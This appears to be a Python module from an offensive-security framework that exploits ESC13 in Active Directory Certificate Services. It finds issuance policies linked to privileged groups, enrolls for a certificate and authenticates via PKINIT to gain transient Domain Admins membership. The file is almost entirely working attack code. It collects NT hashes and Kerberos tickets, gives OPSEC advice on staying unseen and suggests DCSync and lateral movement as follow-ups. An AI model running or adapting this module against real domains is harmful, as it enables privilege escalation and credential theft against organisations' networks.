"""
winxploit.modules.ad.adcs.esc13 - ESC13: OID Group Link Abuse
===============================================================

Exploits **ESC13** -- abuse of issuance policies linked to AD groups
via the OID group link mechanism.  When a certificate template has an
issuance policy OID whose AD object has the ``msDS-OIDToGroupLink``
attribute pointing to a group, any user who enrolls in that template
and obtains a certificate with that policy is treated as a member of
the linked group for the duration of the certificate's validity.

**Vulnerability conditions**:

1. A certificate template has an issuance policy (``msPKI-Certificate-Policy``).
2. The issuance policy OID object (under ``CN=OID,CN=Public Key
   Services,CN=Services,CN=Configuration``) has the
   ``msDS-OIDToGroupLink`` attribute set to a high-value group DN
   (e.g., Domain Admins, Enterprise Admins).
3. The template allows enrollment by the attacker.
4. The template has client authentication EKU or can be chained.

**Attack flow**:

1. Enumerate OID objects with ``msDS-OIDToGroupLink`` pointing to
   high-value groups.
2. Identify templates that use these issuance policies.
3. Request a certificate from the template.
4. Authenticate with the certificate -- the user is granted membership
   in the linked group for the Kerberos ticket lifetime.

**OPSEC Considerations**:

- Standard certificate enrollment event.
- The group membership is transient (certificate-based) and does not
  appear in standard group membership queries.
- OPSEC rating: MEDIUM.

:copyright: (c) 2026 Hackchive Labs
:license: Proprietary
"""

from __future__ import annotations

import json
import logging
from datetime import UTC, datetime
from typing import Any

from winxploit.core.module_base import (
    BaseModule,
    OpsecRating,
    OptionType,
    Reliability,
    RequiredAccess,
)
from winxploit.core.module_result import (
    Artifact,
    ArtifactAction,
    ArtifactType,
    CheckResult,
    CredentialInfo,
    ModuleResult,
)
from winxploit.modules.ad.adcs.certipy_wrapper import CertipyWrapper
from winxploit.utils.locale import sanitize_command_arg

logger = logging.getLogger(__name__)


class ESC13Module(BaseModule):
    """Exploit ESC13: abuse OID group link in issuance policies to gain
    transient membership in high-value groups via certificate enrollment.

    Typical usage::

        use ad/adcs/esc13
        set RHOST 10.0.0.1
        set DOMAIN corp.local
        set USERNAME lowpriv
        set PASSWORD Summer2024!
        set CA_NAME corp-CA
        set TEMPLATE_NAME PolicyTemplate
        set TARGET_GROUP "Domain Admins"
        run
    """

    name = "ad/adcs/esc13"
    description = (
        "ESC13 -- abuse OID group link in issuance policies to gain "
        "transient high-value group membership via certificate enrollment"
    )
    authors = [
        "Jonas Bucher (original ESC13 research)",
        "Hackchive Labs",
    ]
    references = [
        "https://posts.specterops.io/adcs-esc13-abuse-technique-fda4272fbd53",
        "https://github.com/ly4k/Certipy",
        "https://attack.mitre.org/techniques/T1649/",
    ]
    mitre_attack = ["T1649"]
    target_os = ["Windows"]
    required_privileges: list[str] = []
    required_access = RequiredAccess.NONE
    opsec_rating = OpsecRating.MEDIUM
    opsec_artifacts = [
        "Certificate enrollment event (Event ID 4887)",
        "PKINIT authentication with issuance policy extension",
        "Transient group membership in Kerberos ticket",
    ]
    reliability = Reliability.EXPERIMENTAL
    cleanup_supported = False

    def _register_options(self) -> None:
        self.register_option(
            name="RHOST",
            description="Target Domain Controller IP or hostname",
            option_type=OptionType.ADDRESS,
            required=True,
        )
        self.register_option(
            name="DOMAIN",
            description="Target Active Directory domain",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="USERNAME",
            description="Domain username for authentication",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="PASSWORD",
            description="Password for authentication",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="NTLM_HASH",
            description="NTLM hash for pass-the-hash",
            option_type=OptionType.STRING,
            required=False,
        )
        self.register_option(
            name="CA_NAME",
            description="Certificate Authority name",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TEMPLATE_NAME",
            description="Template with issuance policy linked to a group",
            option_type=OptionType.STRING,
            required=True,
        )
        self.register_option(
            name="TARGET_GROUP",
            description="Target group linked via OID (for verification)",
            option_type=OptionType.STRING,
            required=False,
            default="Domain Admins",
        )
        self.register_option(
            name="LDAP_SCHEME",
            description="LDAP scheme",
            option_type=OptionType.ENUM,
            required=True,
            default="ldaps",
            choices=["ldap", "ldaps"],
        )

    async def check(self, session: Any) -> CheckResult:
        """Check for ESC13 vulnerable templates with OID group links."""
        wrapper = self._build_wrapper()
        rhost = self.get_option("RHOST")
        domain = self.get_option("DOMAIN")

        try:
            find_result = await wrapper.find(
                session,
                vulnerable=True,
                json_output=True,
                stdout_output=True,
                scheme=self.get_option("LDAP_SCHEME"),
            )

            template_name = self.get_option("TEMPLATE_NAME")
            for tpl in find_result.vulnerable_templates:
                if tpl.template_name.lower() == template_name.lower():
                    if any("ESC13" in v.upper() for v in tpl.vulnerabilities):
                        return CheckResult.likely_vulnerable(
                            confidence=0.90,
                            details=(
                                f"Template '{template_name}' has issuance policy "
                                f"with OID group link (ESC13)"
                            ),
                        )

            # Fallback: check for OID group links directly
            group_links = await self._enumerate_oid_group_links(
                session, domain, rhost,
            )
            if group_links:
                return CheckResult.likely_vulnerable(
                    confidence=0.75,
                    details=(
                        f"Found {len(group_links)} OID object(s) with "
                        f"msDS-OIDToGroupLink set"
                    ),
                )

            return CheckResult.not_vulnerable(
                details="No OID group links found",
            )
        except Exception as exc:
            return CheckResult(
                vulnerable=False, confidence=0.0, details=f"Check failed: {exc}",
            )

    async def run(self, session: Any) -> ModuleResult:
        """Exploit ESC13: enroll in policy-linked template for group membership."""
        start_time = datetime.now(UTC)
        output_lines: list[str] = []
        credentials: list[CredentialInfo] = []
        artifacts: list[Artifact] = []

        ca_name = self.get_option("CA_NAME")
        template_name = self.get_option("TEMPLATE_NAME")
        target_group = self.get_option("TARGET_GROUP")
        domain = self.get_option("DOMAIN")
        rhost = self.get_option("RHOST")
        username = self.get_option("USERNAME")
        scheme = self.get_option("LDAP_SCHEME")

        output_lines.append("=" * 72)
        output_lines.append("  ESC13 -- OID Group Link Exploitation")
        output_lines.append("=" * 72)
        output_lines.append("")
        output_lines.append(f"  Target DC:      {rhost}")
        output_lines.append(f"  Domain:         {domain}")
        output_lines.append(f"  CA:             {ca_name}")
        output_lines.append(f"  Template:       {template_name}")
        output_lines.append(f"  Target group:   {target_group}")
        output_lines.append("")

        wrapper = self._build_wrapper()

        try:
            # Step 1: Enumerate OID group links
            output_lines.append("[*] Step 1: Enumerating OID group links ...")
            group_links = await self._enumerate_oid_group_links(
                session, domain, rhost,
            )

            if group_links:
                for link in group_links:
                    output_lines.append(
                        f"[+]   OID: {link.get('oid', 'N/A')} -> "
                        f"Group: {link.get('group_dn', 'N/A')}"
                    )
            else:
                output_lines.append("[*]   No explicit OID group links found via LDAP")
                output_lines.append("[*]   Proceeding based on Certipy enumeration ...")
            output_lines.append("")

            # Step 2: Request certificate with issuance policy
            output_lines.append("[*] Step 2: Requesting certificate from policy template ...")
            output_lines.append(
                "[*]   The certificate will contain the issuance policy OID"
            )
            output_lines.append(
                f"[*]   which links to '{target_group}' via msDS-OIDToGroupLink"
            )

            req_result = await wrapper.req(
                session,
                ca=ca_name,
                template=template_name,
                scheme=scheme,
            )

            if not req_result.success or not req_result.pfx_path:
                return ModuleResult.failure(
                    error=(
                        f"Certificate request failed: "
                        f"{'; '.join(req_result.errors) or 'Unknown'}"
                    ),
                    output="\n".join(output_lines),
                )

            output_lines.append(f"[+] Certificate obtained: {req_result.pfx_path}")
            artifacts.append(Artifact(
                artifact_type=ArtifactType.FILE,
                path=req_result.pfx_path,
                action=ArtifactAction.CREATED,
                description=(
                    f"ESC13 certificate with issuance policy "
                    f"(grants {target_group} membership)"
                ),
            ))
            output_lines.append("")

            # Step 3: Authenticate with certificate
            output_lines.append("[*] Step 3: Authenticating via PKINIT ...")
            output_lines.append(
                f"[*]   The resulting TGT will include '{target_group}' "
                f"in the PAC group membership"
            )

            auth_result = await wrapper.auth(
                session,
                pfx=req_result.pfx_path,
                domain=domain,
                dc_ip=rhost,
            )

            if auth_result.success:
                output_lines.append("[+] PKINIT authentication successful!")
                output_lines.append(
                    f"[+]   User is now a transient member of '{target_group}'"
                )
                if auth_result.nt_hash:
                    output_lines.append(f"[+]   NT hash: {auth_result.nt_hash}")
                    credentials.append(CredentialInfo(
                        cred_type="ntlm_hash",
                        domain=domain,
                        username=auth_result.username or username,
                        value=auth_result.nt_hash,
                        source=f"ESC13 OID group link to '{target_group}'",
                    ))
                if auth_result.ccache_path:
                    output_lines.append(f"[+]   ccache: {auth_result.ccache_path}")
                    artifacts.append(Artifact(
                        artifact_type=ArtifactType.FILE,
                        path=auth_result.ccache_path,
                        action=ArtifactAction.CREATED,
                        description=f"TGT with {target_group} membership",
                    ))
            else:
                output_lines.append("[-] PKINIT authentication failed")

            output_lines.append("")
            output_lines.append("=" * 72)
            output_lines.append("  ESC13 RESULTS")
            output_lines.append("=" * 72)
            output_lines.append(f"  Certificate:     {'Obtained' if req_result.success else 'Failed'}")
            output_lines.append(
                f"  Auth:            {'Success' if auth_result.success else 'Failed'}"
            )
            output_lines.append(f"  Group granted:   {target_group}")
            output_lines.append("")
            output_lines.append("  [!] Group membership is transient (certificate lifetime)")
            output_lines.append(
                "  [!] Use the TGT quickly before certificate expires"
            )
            output_lines.append("=" * 72)

        except Exception as exc:
            return ModuleResult.failure(
                error=f"ESC13 exploitation failed: {exc}",
                output="\n".join(output_lines),
            )

        end_time = datetime.now(UTC)
        return ModuleResult.ok(
            output="\n".join(output_lines),
            structured_data={
                "esc_variant": "ESC13",
                "ca_name": ca_name,
                "template_name": template_name,
                "target_group": target_group,
                "certificate_obtained": req_result.success,
                "pkinit_success": auth_result.success,
                "transient_group_membership": target_group if auth_result.success else None,
            },
            credentials_found=credentials,
            artifacts_created=artifacts,
            mitre_techniques_used=["T1649"],
            next_recommended=[
                "credential/kerberos/dcsync",
                "lateral/psexec",
                "lateral/wmiexec",
            ],
            start_time=start_time,
            end_time=end_time,
        )

    async def _enumerate_oid_group_links(
        self, session: Any, domain: str, dc: str,
    ) -> list[dict[str, str]]:
        """Enumerate OID objects with msDS-OIDToGroupLink set."""
        # Sanitize all user-controlled inputs to prevent command injection
        s_dc = sanitize_command_arg(dc)
        s_domain = sanitize_command_arg(domain)
        s_username = sanitize_command_arg(self.get_option("USERNAME"))
        s_password = sanitize_command_arg(self.get_option("PASSWORD") or "")

        base_dn = ",".join(f"DC={p}" for p in s_domain.split("."))
        config_dn = f"CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,{base_dn}"

        cmd = (
            f"python3 -c \""
            f"import ldap3, json; "
            f"s = ldap3.Server('{s_dc}', get_info=ldap3.ALL); "
            f"c = ldap3.Connection(s, user='{s_domain}\\\\{s_username}', "
            f"password='{s_password}', auto_bind=True); "
            f"c.search('{config_dn}', "
            f"'(msDS-OIDToGroupLink=*)', "
            f"attributes=['msPKI-Cert-Template-OID', 'msDS-OIDToGroupLink', 'displayName']); "
            f"results = []; "
            f"[results.append({{"
            f"'oid': str(e['msPKI-Cert-Template-OID']) if hasattr(e, 'msPKI-Cert-Template-OID') else '', "
            f"'group_dn': str(e['msDS-OIDToGroupLink']), "
            f"'display_name': str(e.get('displayName', ''))"
            f"}}) for e in c.entries]; "
            f"print(json.dumps(results))"
            f"\""
        )

        try:
            result = await session.execute(cmd)
            stdout = result.stdout if hasattr(result, "stdout") else str(result)
            if stdout.strip():
                return json.loads(stdout.strip())
        except Exception as exc:
            logger.error("OID group link enumeration failed: %s", exc)
        return []

    def _build_wrapper(self) -> CertipyWrapper:
        return CertipyWrapper(
            target=self.get_option("RHOST"),
            domain=self.get_option("DOMAIN"),
            username=self.get_option("USERNAME"),
            password=self.get_option("PASSWORD"),
            ntlm_hash=self.get_option("NTLM_HASH"),
        )
